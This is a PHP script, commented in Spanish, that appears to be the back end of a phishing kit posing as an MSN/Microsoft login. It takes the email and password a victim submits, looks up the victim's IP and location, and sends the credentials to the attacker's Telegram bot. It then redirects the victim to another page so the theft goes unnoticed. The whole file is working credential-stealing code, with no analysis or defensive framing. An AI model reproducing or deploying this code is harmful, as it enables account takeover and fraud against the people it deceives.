<?php
@session_start();
ini_set("display_errors", 0);

// ===== 1️⃣ Capturar la IP real del visitante =====
function getUserIP() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) return $_SERVER['HTTP_CF_CONNECTING_IP']; // Cloudflare
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    return $_SERVER['REMOTE_ADDR'];
}
$ip = getUserIP();

// ===== 2️⃣ Obtener geolocalización usando la IP real =====
$geo = @json_decode(file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,isp,query"), true);
$country = $geo['country'] ?? 'Desconocido';
$region  = $geo['regionName'] ?? 'Desconocido';
$city    = $geo['city'] ?? 'Desconocido';
$isp     = $geo['isp'] ?? 'Desconocido';

// ===== 3️⃣ Capturar datos del formulario =====
$k1 = $_POST['af'] ?? '';
$k2 = $_POST['af2'] ?? '';

if (!empty($k1) && !empty($k2)) {
    // Zona horaria y hora actual
    date_default_timezone_set("America/Bogota");
    $time = date("Y-m-d H:i:s");

    // ===== 4️⃣ Token y chat_id =====
    include 'tlg.php'; // Aquí defines $token y $chat_id

    // ===== 5️⃣ Preparar mensaje para Telegram =====
    $msg  = "🔐 <b>MSN2025K</b>\n";
    $msg .= "📧 <b>CorR:</b> <code>$k1</code>\n";
    $msg .= "🔑 <b>ClaV:</b> <code>$k2</code>\n\n";
    $msg .= "🌐 <b>IP:</b> <code>$ip</code>\n";
    $msg .= "📍 <b>Ubicación:</b> <b>$city</b>, <b>$region</b>, <b>$country</b>\n";
    $msg .= "🏢 <b>ISP:</b> <b>$isp</b>\n";
    $msg .= "🕒 <b>Hora:</b> <i>$time</i>";

    // ===== 6️⃣ Enviar a Telegram =====
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
        'chat_id' => $chat_id,
        'text' => $msg,
        'parse_mode' => 'HTML'
    ]));

    // ===== 7️⃣ Redirección =====
    header("Location: index1111.html");
    exit;
}
?>
